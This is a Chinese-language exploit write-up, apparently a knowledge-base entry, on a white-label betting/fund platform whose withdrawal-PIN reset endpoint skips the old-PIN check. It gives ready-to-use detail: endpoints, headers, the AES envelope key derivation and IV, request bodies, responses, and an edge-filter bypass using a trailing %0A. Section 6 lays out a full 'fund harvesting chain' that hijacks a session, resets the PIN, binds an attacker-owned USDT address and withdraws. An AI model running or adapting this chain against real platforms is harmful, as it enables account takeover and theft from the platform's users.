# WG-lobby 白标资金盘：提现密码可仅凭会话重置（modifyWithdrawPass 不校验旧密码 + verifyWithdrawPass fail-open）

## 0. 一句话结论
`POST /hall/api/member/user/security/modifyWithdrawPass` 只收新密码 `withdraw_pass`（和可选的 `secondVerify`），**服务端不校验旧提现密码、也不强制先调用前置验证端点**；而前置「验旧密码」端点 `verifyWithdrawPass` 对任意输入都返回 `code=1/data=null`（fail-open）。任何持有会员会话 `session_key` 的攻击者都能把提现密码改成自己知道的值。

影响：提现密码是出金链上原本唯一需要“本人知道”的因子。该因子可在服务端被无凭据改写后，「会话 → 改 pin → verifyWithdrawalPasswordV2 取 UUID → bindCrypto 换出金地址 → cashV3 出金」整条链打通。属 auth-bypass / 业务逻辑。

## 1. 前提
- 目标为 WG-lobby 系白标资金盘：`/hall/api/*` 网关、`siteCode` 区分租户、请求/响应 AES-128-CBC 信封、前端 rolldown/Vite。
- 已持有会员会话 `session_key`（本环境已验证 SK 可经 URL `_ti` token / `getFastLogin` 链取得，并可跨账号兑换）。
- 目标账号**已设置提现密码**（`pinNumber` 非空）。否则改密只是“首次设置”，不构成绕过证据。
- 请求头：
  - `token: <session_key>`
  - `x-object-id: {"uid":"<uid>"}`
  - `x-version: 9`
  - `siteCode: <租户号>`、`currency: <该户币种，如 CNY/USDT>`
  - `x-data-mode: chipher`
- 信封：`AES-128-CBC`，`key = md5(session_key + uid)[:16]`，`IV = 5421698523412578`，明文 JSON → zeroPad → base64。响应同样用该 key 解。
- **代理陷阱**：本机有系统代理时 `requests` 必须 `trust_env=False`、`curl` 必须 `--noproxy '*'`，否则拿到代理页造成假 200。

## 2. 基线：确认旧 pin 有效（必须先做）
```
POST /hall/api/finance/certify/verifyWithdrawalPasswordV2
headers: 上述会话头
body:   <envelope({"withdrawalPassword":"<OLD_PIN>"})>
```
阳性：
```
HTTP 200 / 152B
{"code":1,"msg":"返回成功","data":{"key":"6502ba0d-e57a-49ec-b4a1-1a5e76749132"}}
```
`data.key` 即后续绑定出金地址用的 `withdrawalUUID`。

## 3. 核心：不带旧密码直接改密
**不调用** `verifyWithdrawPass`、**不携带**旧 pin、**不携带** `secondVerify`：
```
POST /hall/api/member/user/security/modifyWithdrawPass
headers: 上述会话头
body:   <envelope({"withdraw_pass":"<NEW_PIN>"})>
```
阳性：
```
HTTP 200 / 88B
{"code":1,"msg":"返回成功","data":{}}
```
`secondVerify` 三种形态均成功（实测同一账号各 1 次，不重放）：
| 体 | 结果 |
|---|---|
| `{"withdraw_pass":"864209"}` | `code=1` |
| `{"withdraw_pass":"864209","secondVerify":null}` | `code=1` |
| `{"withdraw_pass":"864209","secondVerify":{"type":0}}` | `code=1` |

> 未绑定手机/邮箱的账号传 `{"type":0}` 即可。已绑定二次验证因子的账号本轮未测。

## 4. 位移判据（必做，否则可能只是假 200）
```
POST /hall/api/finance/certify/verifyWithdrawalPasswordV2 {"withdrawalPassword":"<NEW_PIN>"}
→ HTTP 200 / 152B {"code":1,"data":{"key":"4a520be8-e60d-441f-abab-bd459b41bc51"}}

POST /hall/api/finance/certify/verifyWithdrawalPasswordV2 {"withdrawalPassword":"<OLD_PIN>"}
→ HTTP 200 / 113B {"code":423,"errorCode":4105423,
   "msg":"The withdrawal password is incorrect, please re-enter"}
```
新值能换出 UUID、旧值 423/4105423 —— 证明服务端密码字段**真实位移**，不是会话内幻觉或空实现。

## 5. 反证前置端点是 fail-open
```
POST /hall/api/member/user/security/verifyWithdrawPass {"withdraw_pass":"<OLD_PIN 已失效>"}
→ HTTP 200 / 88B {"code":1,"msg":"返回成功","data":null}

POST /hall/api/member/user/security/verifyWithdrawPass {"withdraw_pass":"753159"}  # 随机错值
→ HTTP 200 / 88B {"code":1,"msg":"返回成功","data":null}
```
任意输入（含已失效值、随机错值）都回成功 → 前端“先验证再修改”的顺序调用只是装饰，服务端不以此为门槛。

## 6. 串成资金收割链
1. 取得/兑换会员 `session_key`（本任务已验证 `_ti` token / `getFastLogin` 链，SK 即完整会话凭证）。
2. `POST /hall/api/member/user/security/status` 确认 `withdrawPass` 已设置。
3. 本条的 `modifyWithdrawPass` → 把提现密码改成任意已知值。
4. `verifyWithdrawalPasswordV2`（新 pin）→ 取 `withdrawalUUID`。
5. `POST /hall/api/finance/certify/bindCrypto` `{name,coinType:"USDT",protocol:"TRC-20",address:<自有TRON地址>,submit:true,twoStepVerifyInfo:null,withdrawalUUID}` → 改绑出金地址（该环节同样无二次验证，见知识库条目 `wg-lobby-bindcrypto-no-2fa-withdraw-address-bind`）。
6. `POST /hall/api/finance/certify/cashV3`（新 pin + 自绑地址）出金。此时剩余门槛只有账户可用余额/风控额度，**旧 pin 已不再是门槛**。

## 7. 失败时常见原因
| 现象 | 原因 / 处置 |
|---|---|
| `1001` / 未登录 / 空 data | 信封 key 错（必须 `md5(session_key+uid)[:16]`）、`uid` 与 `x-object-id` 不一致、缺 `x-version:9` |
| 返回 88B 但 `code≠1` | 加密键或字段名错；正文键是 `withdraw_pass`（下划线），不是 `withdrawPass`/`password` |
| 改密后旧 pin 仍可用 | 请求被边缘拦（假 200/403 极短体）。试路径尾部 `%0A`（如 `.../modifyWithdrawPass%0a`）并确保带 `x-version: 9`；也可能是打到了别的租户 |
| 改密成功但 verifyWithdrawalPasswordV2 报 41050/参数错 | 该户 `currency` 头与租户不一致；`siteCode` 用错 |
| 假 200 / 代理页 | 未绕系统代理：`trust_env=False` + `--noproxy '*'` |
| 新 pin 有效却出不了金 | 不是本条问题——查余额（`41050 User withdrawal funds insufficient`）或风控/审核状态 |

## 8. 判型要点（30 秒）
- 前端在改密前顺序调用 `verifyWithdrawPass` 是**装饰**：直接跳过它发 `modifyWithdrawPass`，只要 `code=1` 就是本条。
- 必须做第 4 节位移判据，否则无法区分“接口空实现返回成功”和“真的改了密码”。
- 只改一次、不回滚；自控账号上操作，避免影响真实用户。

## 9. 边界与未测项
- 只在 siteCode=1619 单租户实测；同族其它租户（即同类 `/hall/api` 白标）未逐个验证，判型同构概率高但需自行复测。
- 已绑定手机/邮箱二次验证的账号：`secondVerify` 形态未测。
- 未取得该接口的前端静态契约原文，字段名以实测请求为准。